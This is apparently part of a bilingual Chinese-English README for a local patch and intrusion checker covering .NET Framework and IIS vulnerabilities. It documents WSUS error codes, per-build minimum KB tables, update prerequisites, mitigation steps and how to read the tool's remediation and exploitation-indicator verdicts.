| HTTP 401 / 403 / 404 / 503 | 401、403 核对客户端接口的身份验证和访问权限。404 核对 WSUS 站点绑定和虚拟目录。503 核对 `WsusPool` 状态。 | For 401 or 403 check client service authentication and permissions. For 404 check the WSUS site bindings and virtual directories. For 503 check `WsusPool`. |
| `SOAP_RegistrationRequired` | 请核对[按需登记选项](#wsus-按需登记--wsus-registration-on-request)。若登记后仍要求登记，请管理员核对客户端记录、权限及负载均衡节点。 | Review [registration settings](#wsus-按需登记--wsus-registration-on-request). If WSUS still requires registration, ask the administrator to check the client record, permissions and load balancer. |
| `REGISTRATION_INFO` | 必要字段未核实，未发送登记请求。`Downloads.Diagnostic.RegistrationField` 只显示失败字段名。请核对读取权限，图形版可在 **下载配置 → WSUS** 中补录。 | A required field could not be verified. No registration request was sent. `Downloads.Diagnostic.RegistrationField` identifies the field without exposing its value. Check read access. In the GUI, use **View / Fill in** under **WSUS**. |
| SOAP | 按阶段核对配置与授权、`SyncUpdates` 同步、`GetExtendedUpdateInfo` / `GetExtendedUpdateInfo2` 元数据、`GetFileLocations` 文件位置。HTTP 500 如附 SOAP 错误码，请同时核对该码。 | Check configuration and authorization, `SyncUpdates` for synchronization, `GetExtendedUpdateInfo` / `GetExtendedUpdateInfo2` for metadata or `GetFileLocations` for file locations. For HTTP 500 also review any SOAP fault code. |
| `QUERY_ONLY` | PowerShell 仅查询模式。单项返回了匹配地址，尚未下载或验证文件。 | PowerShell query-only mode. A matching URL was returned for this item. The file has yet to be downloaded and verified. |
| `NO_LOCATION` | WSUS 没有返回匹配的 CAB、MSU 或 EXE 地址。请核对产品、分类、客户端组、审批和同步。 | WSUS returned no matching CAB, MSU or EXE URL. Check product, classification, client group, approvals and synchronization. |
| `State=ACCESS_DENIED` | 文件请求返回 401 或 403，核对内容目录权限和 SSL 要求。若是本地文件阶段的 `Code=ACCESS_DENIED`，查 `Packages` 权限。 | For HTTP 401 or 403, check content permissions and SSL requirements. For `Code=ACCESS_DENIED` during local file operations, check `Packages` permissions. |
| `MISSING` | WSUS 已返回文件地址，该地址返回 404 或 410。核对文件是否缓存及路径是否有效。 | WSUS provided a file URL that returned 404 or 410. Check the cached file and advertised path. |
| `HTTP_CONTENT_DISABLED` | HTTPS 查询成功，WSUS 返回同主机 HTTP 8530 的文件地址。若可接受明文风险，可勾选 **允许同机 HTTP 8530 下载** 后重试。 | The HTTPS query succeeded and WSUS returned an HTTP file on port 8530 of the same host. If you accept the plaintext risk, enable **Allow HTTP content on port 8530** and retry. |
| `HASH_ERROR` / `SIGNATURE_ERROR` | 大小、SHA-256 或微软签名校验失败。该文件未被采用，请核对完整包和签名信任链。 | Size, SHA-256 or Microsoft signature verification failed. The file was rejected. Check the complete package and signing trust chain. |
| `SOURCE_REJECTED` | 文件地址超出允许范围。核对文件的协议、主机、端口和路径。其他来源请走企业更新流程。 | The file URL is outside the allowed scope. Check the file's protocol, host, port and path. Use your enterprise update process for other sources. |

**如何理解旧版 404。** 2.5.0 在没有返回位置时会按 Catalog MSU 的 SHA-1 推测路径。此时 `NO_LOCATION` 伴随的 404 仅说明推测路径未找到文件。WSUS 仍可能提供同一 KB 的其他文件。2.6.0 停止推测地址。只有 WSUS 返回的实际文件地址响应 404 或 410 时，才会报告 `MISSING`。

**Interpreting older 404 responses.** When WSUS returned no location, 2.5.0 tried a path derived from the Catalog MSU's SHA-1. A 404 accompanying `NO_LOCATION` in that case applied only to the guessed path. WSUS could still offer other files for that KB. Version 2.6.0 never constructs a file URL. `MISSING` requires a 404 or 410 from an advertised file URL.

以 [KB5137299](https://support.microsoft.com/en-us/servicing/dotnetframework/windows-11/26h2/december-8-2026-5137299) 为例，Windows 11 26H2（Build 26300）适用的 .NET Framework 3.5 和 4.8.1 对应一个 x64 Catalog MSU，WSUS 可分发其中的 CAB。请管理员核对产品 `Windows 11, version 26H2`、分类 `Security Updates`、审批与缓存。两种文件摘要不同，详见[身份与摘要对照](design/nemes-local/REVIEW.md#wsus-kb5137299)。

For [KB5137299](https://support.microsoft.com/en-us/servicing/dotnetframework/windows-11/26h2/december-8-2026-5137299) on Windows 11 26H2 (build 26300), one x64 Catalog MSU covers applicable .NET Framework 3.5 and 4.8.1 components. WSUS can distribute the CAB inside it. Have the administrator check `Windows 11, version 26H2`, `Security Updates`, approval and cached content. See the [identity and digest comparison](design/nemes-local/REVIEW.md#wsus-kb5137299) for the two distinct files.

**手动获取 KB5137299。** 如 WSUS 只有 CAB 且仍需 MSU，请在获准访问外网的设备上核对 [Microsoft Update Catalog 的 Windows 11 26H2 x64 条目](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=556e7fdd-6b2b-432a-a4ae-380165dabd0e)，在 [KB5137299 下载列表](https://www.catalog.update.microsoft.com/Search.aspx?q=KB5137299) 选择对应的 x64 MSU。按企业流程核对 SHA-256 和微软签名后，再转入内网。程序不会自动访问这些链接。

**Getting KB5137299 manually.** If WSUS offers only a CAB and you need an MSU, use a device approved for external access to verify the [Windows 11 26H2 x64 entry in Microsoft Update Catalog](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=556e7fdd-6b2b-432a-a4ae-380165dabd0e) and select the matching x64 MSU from the [KB5137299 download list](https://www.catalog.update.microsoft.com/Search.aspx?q=KB5137299). Check SHA-256 and the Microsoft signature before importing the file through your enterprise process. The app never opens these links automatically.

每个文件只向对应的主机请求，禁止自动降级和重定向。程序保持更新策略不变，并核对补丁大小、SHA-256 和微软签名。

The client requests each file only from its designated host and blocks automatic downgrades and redirects. It leaves update policy unchanged and verifies file size, SHA-256 and the Microsoft signature.

[微软 WSUS TLS 配置指南 / Microsoft WSUS TLS guidance](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus#23-secure-wsus-with-the-tls-protocol)

#### 本机补丁清单 / Host update plan

**先确认组件，再看缺失的 KB。** 2.9.5 分别确认 .NET Framework 3.5、4.x 和 IIS Web 服务。仅安装 3.5 时只核对 CLR 2，3.5 与 4.x 共存时同时核对 CLR 2 和 CLR 4。确认某项组件未安装时，相应漏洞的补丁和重启均为 `NOT_APPLICABLE`，清单排除该项。证据不足或冲突时保留未知，不能判为通过。

**Check the installed components first.** Version 2.9.5 checks .NET Framework 3.5, 4.x and the IIS web service separately. It checks CLR 2 for 3.5 alone and both CLR 2 and CLR 4 when the branches coexist. Confirmed absence makes the corresponding patch and reboot checks `NOT_APPLICABLE` and removes that requirement from the plan. Missing or conflicting evidence prevents a pass.

在 `result.json` 中，先看 `Net35Known`。只有它为 `true` 时，`Net35` 才能说明 3.5 是否安装。`Net4Installed` 记录 4.x，`FrameworkInstalled` 汇总两支。两支均确认未安装才标为 `false`，状态无法确认时为 `null`。

In `result.json`, use `Net35` only when `Net35Known` is `true`. Check `Net4Installed` for 4.x. The combined `FrameworkInstalled` flag is `false` only when both branches are confirmed absent. A null flag means the status is unknown.

| `result.json` → `Decision.Plan` | 中文 | English |
| --- | --- | --- |
| `KBs` / `Count` | 本机适用的常规 KB 组合及数量。适用范围或基线未确定时保留已知项，数量为 `null`。 | Standard packages for the installed components. Unknown scope or baseline leaves a partial list and a null count. |
| `CoveredKBs` | 已确认安装的实际 KB，按 `EvidenceKB` 去重，可包含替代包。仍须核对版本与生效状态。 | Distinct installed KBs from `EvidenceKB`, including verified replacements. Check versions and activation separately. |
| `MissingKBs` | 明确缺失、需安装的 KB。版本低于修复基线且完整安装登记中未检出覆盖该项的更新。 | Confirmed missing updates. The version is below the fixed level and a complete inventory shows no applicable update covering it. |
| `UnverifiedKBs` | 已知适用但安装证据待核实的 KB。请核对部署记录和替代关系。 | Known requirements with uncertain installation evidence. Check deployment and supersedence records. |
| `MissingCount` | 确认缺失数量。`Count` 为 `null` 或有待核实项时为 `null`，此时仍可查看已确认缺项。 | Number missing. A null `Count` or any unverified item makes this null. Confirmed missing items remain listed. |

KB 列表均为字符串，以逗号和空格分隔，无项时为 `""`。三项均不适用时，两个数量均为 `0`。汇总时，`SummaryEn.StandardKBs` 和 `StandardKBCount` 对应 `KBs` 和 `Count`，其余四项同名。CSV 英文列加 `EN_` 前缀。

KB lists are comma-and-space separated strings, empty (`""`) when there are no entries. Both counts are `0` when none of the three CVEs applies. In `SummaryEn`, `StandardKBs` and `StandardKBCount` correspond to `KBs` and `Count`. The other four names are unchanged. English CSV columns use the `EN_` prefix.

例如 Windows 11 26H2 未安装 IIS 时，仍需核对 HTTP.sys。已核实 KB5135566 时，无需仅为 HTTP.sys 补装 KB5143579。使用 .NET Framework 4.8.1 时仍需另查 KB5137299。

On Windows 11 26H2 without IIS, check HTTP.sys independently. A verified KB5135566 satisfies this check. Check KB5137299 separately for .NET Framework 4.8.1.

#### .NET 与 IIS 的最少补丁 / Minimum .NET and IIS updates

HTTP.sys 的独立基线和合并方式见上面的 2.9.5 对照表。See the HTTP.sys table above for cumulative coverage.

**下表假设两项漏洞均适用且尚未安装相关更新。** .NET Framework 更新修复 CVE-2026-142748，Windows 带外更新修复 IIS 的 CVE-2026-105519。按产品、Build 和已安装分支选行。仅安装 3.5 时选 3.5 行。3.5 与 4.x 共存时优先选组合行，没有组合行则选对应的 4.x 行。表中已合并重复项与已验证的替代关系。已安装有效替代包或热补丁时无需重复安装。

**This reference assumes both CVEs apply to an initially unpatched host.** The .NET Framework update addresses CVE-2026-142748 and the out-of-band Windows update addresses CVE-2026-105519 in IIS. Match the product and build. Use the 3.5 row for 3.5 alone. For 3.5 alongside 4.x, use the mixed row when available or the matching 4.x row otherwise. Counts reflect deduplication and verified supersedence. Verified replacements and eligible hotpatches need no duplicate installation.

UBR 为系统版本最后一段，例如 Server 2022 的常规修复基线为 10.0.20348.6019。Build 26100 要区分服务器和客户端。如有前置更新，请按要求分阶段安装和重启。完成常规修复后请整机重启。仅重启 IIS 或回收应用池无法代替整机重启。

UBR is the last part of the OS version. For example, the standard Server 2022 baseline is 10.0.20348.6019. Build 26100 has different server and client updates. Follow any prerequisite installation and reboot steps first. Reboot the host after the standard fixes. Restarting IIS or recycling application pools is insufficient.

| Windows | Build | .NET Framework | CVE-2026-142748 · .NET | CVE-2026-105519 · IIS | 合并后最少 KB / Minimum KBs | 数量 / Count | IIS UBR |
| --- | --- | --- | --- | --- | --- | ---: | ---: |
| Server 2016 / Win 10 1607 | 14393 | 3.5 | KB5134786 | KB5143581 | **KB5143581** | 1 | 9784 |
| Server 2016 / Win 10 1607 | 14393 | 4.6.2–4.7.2 | KB5134786 | KB5143581 | **KB5143581** | 1 | 9784 |
| Server 2016 / Win 10 1607 | 14393 | 4.8 | KB5137295 | KB5143581 | **KB5137295 + KB5143581** | 2 | 9784 |
| Server 2016 / Win 10 1607 | 14393 | 3.5 + 4.8 | KB5137295 + KB5134786 | KB5143581 | **KB5137295 + KB5143581** | 2 | 9784 |
| Server 2019 / Win 10 1809 | 17763 | 3.5 | KB5137290 | KB5143582 | **KB5137290 + KB5143582** | 2 | 9625 |
| Server 2019 / Win 10 1809 | 17763 | 4.7.2 | KB5137290 | KB5143582 | **KB5137290 + KB5143582** | 2 | 9625 |
| Server 2019 / Win 10 1809 | 17763 | 4.8 | KB5137289 | KB5143582 | **KB5137289 + KB5143582** | 2 | 9625 |
| Server 2022 | 20348 | 3.5 | KB5137287 | KB5143584 | **KB5137287 + KB5143584** | 2 | 6019 |
| Server 2022 | 20348 | 4.8 | KB5137287 | KB5143584 | **KB5137287 + KB5143584** | 2 | 6019 |
| Server 2022 | 20348 | 4.8.1 | KB5137284 | KB5143584 | **KB5137284 + KB5143584** | 2 | 6019 |
| Server 2025 | 26100 | 3.5 | KB5137282 | KB5143580 | **KB5137282 + KB5143580** | 2 | 34034 |
| Server 2025 | 26100 | 4.8.1 | KB5137282 | KB5143580 | **KB5137282 + KB5143580** | 2 | 34034 |
| Win 10 21H2 / 22H2 | 19044 / 19045 | 3.5 | KB5137288 | KB5143583 | **KB5137288 + KB5143583** | 2 | 7943 |
| Win 10 21H2 / 22H2 | 19044 / 19045 | 4.8 | KB5137288 | KB5143583 | **KB5137288 + KB5143583** | 2 | 7943 |
| Win 10 21H2 / 22H2 | 19044 / 19045 | 4.8.1 | KB5137285 | KB5143583 | **KB5137285 + KB5143583** | 2 | 7943 |
| Win 11 24H2 / 25H2 | 26100 / 26200 | 3.5 | KB5137282 | KB5143579 | **KB5137282 + KB5143579** | 2 | 10251 |
| Win 11 24H2 / 25H2 | 26100 / 26200 | 4.8.1 | KB5137282 | KB5143579 | **KB5137282 + KB5143579** | 2 | 10251 |
| Win 11 26H1 | 28000 | 3.5 | KB5138063 | KB5143578 | **KB5138063 + KB5143578** | 2 | 3782 |
| Win 11 26H1 | 28000 | 4.8.1 | KB5137297 | KB5143578 | **KB5137297 + KB5143578** | 2 | 3782 |
| Win 11 26H1 | 28000 | 3.5 + 4.8.1 | KB5137297 + KB5138063 | KB5143578 | **KB5137297 + KB5138063 + KB5143578** | 3 | 3782 |
| Win 11 26H2 | 26300 | 3.5 | KB5137299 | KB5143579 | **KB5137299 + KB5143579** | 2 | 10251 |
| Win 11 26H2 | 26300 | 4.8.1 | KB5137299 | KB5143579 | **KB5137299 + KB5143579** | 2 | 10251 |

- **Server 2016 的前置检查。** 安装 KB5134786 或 KB5143581 前，分别检查 Windows 版本和服务堆栈更新（SSU）。两项都要达标。Windows 至少为 `14393.8246`，即 [KB5062560](https://support.microsoft.com/help/5062560) 或适用的后续累积更新。目标包的最低 SSU 在 Server 2016 上是 `14393.7692`，在 Windows 10 1607 x64 上是 `14393.9503`。微软推荐 [KB5134638](https://support.microsoft.com/help/5134638)（`14393.9773`）或更新的 SSU。
  **Server 2016 prerequisites.** Before installing KB5134786 or KB5143581, check the Windows build and the servicing stack update (SSU) independently. Both must meet their minimums. Windows requires `14393.8246` or later from [KB5062560](https://support.microsoft.com/help/5062560) or a later applicable cumulative update. The target SSU minimum is `14393.7692` on Server 2016 and `14393.9503` on Windows 10 1607 x64. Microsoft recommends [KB5134638](https://support.microsoft.com/help/5134638) (`14393.9773`) or a later SSU.
- **Build 14393 的安装顺序。** 如果需要补装 KB5062560，两个系统均须先满足 SSU `14393.8232`（[KB5062799](https://support.microsoft.com/help/5062799) 或更新版本）。先更新缺失的 SSU，再装所需累积更新，整机重启并复查两项版本，最后安装目标包。若版本未知或与登记冲突，请先核实。前置包不计入表中数量。仅需 .NET 4.8 的 KB5137295 时不追加这两项。
  **Build 14393 installation order.** KB5062560 itself requires SSU `14393.8232` (KB5062799) or later on both systems. Update the stack if needed, install any required cumulative update, reboot and recheck both versions before installing the target package. Resolve missing or conflicting version evidence first. The table excludes prerequisites. These two checks do not apply to KB5137295 for .NET Framework 4.8 alone.
- **Server 2019 先查前置版本。** 例如，`17763.107` 无法直接安装 [KB5143582](https://support.microsoft.com/en-us/servicing/os/windows-10/2026/12/kb5143582-windows-10-1809-security-update)。先核实已安装 [KB5005112](https://support.microsoft.com/help/5005112) 或覆盖它的服务堆栈更新（SSU 至少为 `17763.2111`），再按需安装 [KB5062557](https://support.microsoft.com/en-us/servicing/os/windows-10/2025/07/july-8-2025-kb5062557-os-build-17763-7558) 或适用的后续累积更新（LCU）。整机重启，确认系统至少为 `17763.7558` 且已安装的 SSU 至少为 `17763.7557`，再评估 KB5143582 或经核实的替代包。前置包不计入上表数量。
  **Check Server 2019 prerequisites first.** Build `17763.107` cannot take KB5143582 directly. Verify that KB5005112 or a superseding servicing stack update (SSU `17763.2111` or later) is installed. If needed, install KB5062557 or a later applicable cumulative update (LCU). Reboot and verify both the OS build (`17763.7558` or later) and the installed SSU (`17763.7557` or later). Then reassess KB5143582 or a verified replacement. The counts above exclude prerequisites.
- **Server 2022** 的 [KB5143584](https://support.microsoft.com/help/5143584) 要求 Windows 至少为 `20348.3932` 且已安装的 SSU 至少为 `20348.3920`。系统版本不足时，先安装 [KB5062572](https://support.microsoft.com/help/5062572)（含 SSU KB5062793）或适用的后续累积更新，整机重启后复扫。若系统版本已达标但 SSU 偏低或未知，请核对 CBS 和适用更新，勿降级或重复安装旧包。
  **Server 2022** requires Windows `20348.3932` and installed SSU `20348.3920` or later before KB5143584. On older builds install KB5062572 (includes SSU KB5062793) or an applicable later cumulative update first, reboot and rescan. If Windows meets the minimum but the SSU is older or unknown, check CBS records and applicable updates. Avoid downgrading or reinstalling older packages.
- **一个补丁可覆盖两项的特例。** 在 Build 14393 上，[KB5143581](https://support.microsoft.com/help/5143581) 替代 [KB5134786](https://support.microsoft.com/help/5134786)，覆盖 IIS、.NET 3.5 和 4.6.2 至 4.7.2。仅使用这些分支时（含 3.5 与 4.6.2 至 4.7.2 共存）可安装 [KB5143581](https://support.microsoft.com/help/5143581) 一项，再核实文件和重启。安装了 .NET 4.8 时还需 [KB5137295](https://support.microsoft.com/help/5137295)，包括 3.5 与 4.8 共存的主机。[KB5134786](https://support.microsoft.com/help/5134786) 本身没有 IIS 修复。
  **One-package exception.** On build 14393, [KB5143581](https://support.microsoft.com/help/5143581) supersedes [KB5134786](https://support.microsoft.com/help/5134786) and covers IIS, .NET 3.5 and 4.6.2 through 4.7.2. For any combination of those branches alone, install [KB5143581](https://support.microsoft.com/help/5143581) and verify files and reboot. Systems with 4.8 also need [KB5137295](https://support.microsoft.com/help/5137295), including when 3.5 is present. [KB5134786](https://support.microsoft.com/help/5134786) alone lacks the IIS fix.
- **14393 未安装 IIS，只有 .NET 3.5。** 本机清单仅列 KB5134786。若已安装替代包 KB5143581，`CoveredKBs` 记录 KB5143581，无需补装 KB5134786。
  **Build 14393 with 3.5 alone and no IIS.** The host plan lists only KB5134786. If its replacement KB5143581 is installed, `CoveredKBs` records KB5143581 and no additional KB5134786 is needed.
- **多版本共存。** 在 Windows 11 26H1 上，3.5 单独使用 [KB5138063](https://support.microsoft.com/help/5138063)，4.8.1 使用 [KB5137297](https://support.microsoft.com/help/5137297)。除 14393 和 28000 的分包外，表内各行的 .NET 更新同时覆盖对应的 3.5 组件。逐一核对已安装分支的 System.Web.dll。
  **Multiple runtimes.** Windows 11 26H1 uses [KB5138063](https://support.microsoft.com/help/5138063) for 3.5 and [KB5137297](https://support.microsoft.com/help/5137297) for 4.8.1. Outside the split packages on 14393 and 28000, each listed .NET update covers the corresponding 3.5 components as well. Check System.Web.dll for every installed branch.
- **已核实的 Windows 替代包。** Windows 11 24H2、25H2、26H2 可用 [KB5143899](https://support.microsoft.com/help/5143899)（UBR 10253）替代 [KB5143579](https://support.microsoft.com/help/5143579)。26H1 可用 [KB5143901](https://support.microsoft.com/help/5143901)（UBR 3784）替代 [KB5143578](https://support.microsoft.com/help/5143578)。其他后续版本需查更新目录和部署回执。
  **Verified Windows replacements.** On Windows 11 24H2, 25H2 and 26H2, [KB5143899](https://support.microsoft.com/help/5143899) (UBR 10253) supersedes [KB5143579](https://support.microsoft.com/help/5143579). On 26H1, [KB5143901](https://support.microsoft.com/help/5143901) (UBR 3784) supersedes [KB5143578](https://support.microsoft.com/help/5143578). Check the catalog and deployment records for later updates.
- **热补丁。** 符合条件的 Server 2025 可用 [KB5143588](https://support.microsoft.com/help/5143588)（UBR 33922），Windows 11 24H2、25H2、26H2 可用 [KB5143587](https://support.microsoft.com/help/5143587)（UBR 10187）。仅在相应热补丁已登记、版本精确匹配且证据一致时，IIS 重启项为 NOT_REQUIRED。.NET 重启要求独立判断。
  **Hotpatch.** Eligible Server 2025 devices can use [KB5143588](https://support.microsoft.com/help/5143588) (UBR 33922). Eligible Windows 11 24H2, 25H2 and 26H2 devices can use [KB5143587](https://support.microsoft.com/help/5143587) (UBR 10187). An exact build match, current hotpatch registration and consistent evidence allow NOT_REQUIRED for the IIS reboot. Check the .NET reboot independently.

未列出的系统没有已核实的最少 KB 清单。请核对微软支持周期和适用的扩展安全更新（ESU），必要时安排迁移。

For unlisted systems, no minimum set of KBs has been verified. Check Microsoft support dates and eligibility for Extended Security Updates (ESU). Plan migration as needed.

本机检查覆盖 Windows IIS。使用 ASP.NET Forms 身份验证或基于 URL 授权的应用需要优先复核。另行清点 Visual Studio、IIS Express 及第三方 ASP.NET 宿主并核对厂商更新。仅凭本机补丁状态无法确认可利用性或入侵途径。

The IIS check covers Windows IIS. Prioritize applications using ASP.NET Forms authentication or URL-based authorization. Inventory Visual Studio, IIS Express and third-party ASP.NET hosts separately and verify vendor updates. Local patch status cannot establish exploitability or the entry point of an incident.

[微软联合指导 / Microsoft joint guidance](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/) · [.NET 更新表 / .NET release table](https://learn.microsoft.com/en-us/dotnet/framework/release-notes/2026/12-08-december-cumulative-update) · [IIS 公告 / IIS advisory](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-105519) · [替代依据 / Supersedence evidence](design/nemes-local/REVIEW.md)

#### 修复与缓解 / Remediation and mitigation

以下均为运维人员操作指引。扫描阶段只读取本机证据，不连接云平台、不发起远程探测、不修改站点或防火墙配置。云端或临时措施未经过本机程序验证。

These steps are for operators. The scan reads local evidence only. It makes no cloud connections, sends no probes and changes no site or firewall settings. Verify cloud and temporary controls separately.

[阿里云 ASP.NET 修复最佳实践 / Alibaba Cloud guidance for CVE-2026-142748](https://help.aliyun.com/zh/security-center/use-cases/asp-net-vulnerability-cve-2026-142748-remediation-best-practices#title-fix-sas) 专门针对 .NET 漏洞。IIS 更新和重启要求另按微软公告核对。Follow Microsoft guidance for the separate IIS update and reboot requirements.

##### 云安全中心漏洞修复 / Alibaba Cloud Security Center

在有权限的控制台选择资产区域，进入“风险治理 → 漏洞管理”。用“一键扫描”选择应用漏洞，在“任务管理 → 详情”核对成功、失败和覆盖范围。在“应用漏洞”中搜索 CVE-2026-142748，按受影响资产和修复建议逐台处理。该类漏洞暂不支持一键修复。修复后复扫，并在“漏洞管理设置”安排周期扫描。核对版本授权、资产范围和地域限制，新加坡数据中心的全球区域资产暂不支持 Web 扫描器。

In the authorized console, select the asset region and open Risk Governance → Vulnerability Management. Run a scan for application vulnerabilities. In Task Management, check coverage, successes and failures. Search Application Vulnerabilities for CVE-2026-142748 and follow the per-asset guidance. Remediation is manual. Rescan and configure recurring checks in Vulnerability Management Settings. Verify subscription, scope and region. The global region in the Singapore data center currently lacks Web Scanner support.

##### 手动修复方案 / Manual remediation

优先处理公网 IIS、Exchange、SharePoint 等服务。备份系统、配置和数据盘，准备回滚。按本机适用清单和缺失证据，通过 Windows Update、企业更新平台或微软离线包安装适用更新，同步修订镜像、模板和发布流水线。常规更新完成后整机重启，再次自查，核对安装登记、系统版本、各分支 DLL、工作进程加载记录及重启顺序。验证核心页面、应用池和事件日志。发现异常先保全证据并评估 MachineKey 泄露与轮换。

Prioritize internet-facing IIS, Exchange and SharePoint. Back up system, configuration and data volumes and plan rollback. Apply the relevant packages through Windows Update, enterprise servicing or Microsoft offline media. Refresh images, templates and deployment pipelines. Reboot after all standard updates and rescan. Verify installed KBs, OS revision, DLLs per branch, worker loads and boot order. Check key pages, pools and event logs. Preserve suspicious evidence and assess MachineKey exposure and rotation.

##### 临时缓解措施（无法立即升级时） / Temporary mitigation while updates are delayed

以下措施针对 CVE-2026-142748，不能证明任一漏洞已修复。先在测试环境验证请求校验及 URL 处理兼容性，再考虑在应用 web.config 的 system.web 下将 httpRuntime 的 targetFramework 显式设为 4.6.2 或更高，减少旧版路径处理风险。已使用更高版本时勿降级。

These measures address CVE-2026-142748. Neither CVE can be closed on this basis. Test request validation and URL handling before explicitly setting httpRuntime targetFramework to 4.6.2 or higher under system.web in web.config to reduce legacy path handling risk. Keep higher targets in place.

为所有对外站点（含默认站点）绑定 WAF 模板，按规则名称查找虚拟补丁，确认覆盖、启用并设为拦截。阿里云云防火墙开启互联网边界防护，在“IPS 配置 → 配置防御模块 → 虚拟补丁”核对规则 41000616 的拦截状态。入口层拦截异常路径穿越、异常编码引号及行分隔符，复查拦截日志。启用并留存 IIS 访问日志，限制公网暴露，尽快完成更新。

Apply a WAF template to every exposed site, including the default site. Search for the virtual patch by rule name, verify coverage and enable blocking. In Alibaba Cloud Firewall enable internet perimeter protection and check rule 41000616 under IPS configuration → Defense modules → Virtual patch. Filter path traversal, anomalous encoded quotes and line separators at ingress. Review block logs, enable and retain IIS access logs, restrict exposure and schedule updates promptly.

#### 如何判读 / Read the results

先看第一行“漏洞修复”。完成适用更新及必要重启后重新扫描。
绿色“漏洞修复完成”表示所有适用修复均已核实。已验证的热补丁可按要求免重启。
全部不适用时显示“无适用漏洞”。红色“漏洞修复未完成”时，请核对缺失更新、待重启或仍在使用的旧组件。
黄色“漏洞修复待确认”时，请补充安装、版本或启动证据。

第二行“入侵线索”单独判定，检查结果只覆盖本次可用的证据和时间范围。

- 绿色“入侵线索检查完成”　范围内未发现线索，请保留复验报告。
- 黄色“入侵线索待确认”　补齐日志或核实拦截记录、可疑请求与主机证据。
- 红色“检测到入侵线索，需要联系安全人员”　即使补丁已生效也请立即保全证据。

Read remediation first. After applicable updates and required reboots, rescan.
Green indicates verified fixes or no applicable vulnerabilities. Red means remediation
is incomplete. Yellow means more evidence is needed.
Read the intrusion check independently. Green means no indicators in scope.
Yellow means review is needed. Red means preserve evidence and contact security,
even on a fully patched host.

自动汇总请分别读取 Decision.RemediationVerdict 和 Decision.IntrusionVerdict。
每项的 State 取 PASS（绿）、REVIEW（黄）或 FAIL（红）。中英文文案为 Zh 和 En。
旧版 Risk、RiskEn 和 ExitCode 保留供兼容，退出码不能单独作为修复结论。

For automation use both verdict objects and read State, Zh and En.
Legacy risk fields and process exit codes remain available for older consumers.

2.9.5 的 Rust 与 PowerShell 首屏分别展示三项漏洞的修复状态和利用迹象。**任一单项达标都不能代替综合结论。** 例如，.NET 的安装和重启已核实，但没有 Sysmon 7 加载记录时，`Decision.Framework.PatchState=PATCHED` 和 `Decision.RuntimeState=UNKNOWN` 可以同时出现。先核对模块加载历史，缺少记录本身无需再次重启。

In 2.9.5 the Rust and PowerShell summaries show remediation and signs of exploitation separately for each CVE. **Check the overall verdict even when one patch is verified.** For example, a verified .NET update and reboot can coexist with missing Sysmon 7 records and an unverified runtime. Check module load history. Missing records alone do not warrant another reboot.

| JSON 判定 / Decision | 结果与复核要点 / How to read it |
| --- | --- |
| `Risk` / `RiskEn` / `ExitCode` | 旧版兼容字段。请分开读取两行结论。Legacy compatibility fields. Read both verdicts separately. |
| `Framework` | CVE-2026-142748。核对所有适用的 .NET 包、System.Web.dll 与重启顺序。Check all applicable .NET packages, System.Web.dll versions and reboot order. |
| `HttpSys` | CVE-2026-145705。单独检查 HTTP.sys 和累积更新覆盖。Independent Windows HTTP.sys and supersedence checks. |
| `IIS` | CVE-2026-105519。按 Windows 产品、Build 和 UBR 核对系统更新、重启或热补丁。Verify Windows product, build, UBR, update and reboot or hotpatch evidence. |
| `Plan` | 本机适用、已安装、缺失及待核实的 KB。Applicable, installed, missing and unverified KBs for this host. |
| `ComponentState` | `FIXED`、`OLD`、`UNKNOWN` 分别表示适用文件达标、发现旧文件、证据不足。File versions meet the baseline, an old file was found, or evidence is missing. |
| `RuntimeState` | 上述三种状态用于进程实际加载的版本，`NO_WORKER` 表示未见运行中的工作进程。The same codes apply to loaded versions. `NO_WORKER` means there was no active worker. |
| `IncidentState` | `CORRELATED` 关联行为、`MALICIOUS_FILE` 已知哈希、`REVIEW` 主机线索、`ATTEMPT` 仅可疑请求、`INCOMPLETE` 审计证据不足、`NO_INDICATORS` 范围内未发现。These indicate correlated activity, a known hash, host findings, suspicious requests only, insufficient audit data, or no findings in scope. |
| `CoverageState` | `LIMITED` 有采集缺口，`COMPLETE` 本次范围内未记录缺口。Check `GapGuide` for limitations. Complete coverage applies only to the configured scope. |

##### 按漏洞复核利用迹象 / Review exploitation indicators by CVE

分别查看 `Decision.Framework` 和 `Decision.IIS` 的 `PatchState`、`IncidentState`、`CoverageState` 和 `IncidentAdvice`。**补丁已生效的主机仍可能有历史线索。** `ATTEMPT` 仅表示可疑请求，`REVIEW` 表示需要人工核对。`CORRELATED` 表示多项证据符合紧急复核条件。请立即保全日志、进程和文件，独立核实执行结果、访问授权及入侵路径。

Review `PatchState`, `IncidentState`, `CoverageState` and `IncidentAdvice` in both `Decision.Framework` and `Decision.IIS`. **Patched hosts may still show earlier activity.** `ATTEMPT` means suspicious requests only. `REVIEW` calls for investigation. `CORRELATED` warrants urgent review. Preserve logs, process evidence and files immediately. Independently verify execution, authorization and the entry point.

| 判定 / Check | 证据与限制 | Evidence and limits |
| --- | --- | --- |
| CVE-2026-142748 · .NET | 同一 Sysmon 工作进程 GUID 在 60 秒内依次出现三次去重的 VB 编译、页面程序集加载及独立异常子进程，触发主机紧急复核。还需在编译前发现同站点的专项 W3C 请求，才能建立入口关联。 | Three distinct VB compiler starts, a page assembly load and an independent suspicious child within 60 seconds on one Sysmon worker GUID warrant urgent host review. Entry point attribution also requires a preceding, CVE-specific W3C request on the same site. |
| CVE-2026-105519 · IIS | 匿名敏感资源请求后，同站点异常子进程与已知外联指标命中同一工作进程 GUID 和 PID，可独立于 Defender 建立关联。只有 PID 时，额外的专项 Defender 记录可触发主机紧急复核，入口仍待核实。 | A suspicious anonymous request for a sensitive resource followed by an unusual child and a listed outbound destination on the same site and worker GUID and PID can support correlation independently of Defender. With only a PID, an additional family-specific Defender event can trigger urgent host review. The entry point remains unverified. |
| 敏感资源 / Sensitive resources | 仅对命中组合特征的 W3C 请求核对方法、响应状态和用户字段。路径只提供提示。配置资源命中时核实响应内容、实际授权和 MachineKey 影响。本机扫描不读取站点响应正文或密钥。 | For matched W3C requests the checker reviews method, response status and user fields. Paths are hints. Verify actual access, response content and potential MachineKey exposure separately. The local scan does not inspect site response bodies or keys. |
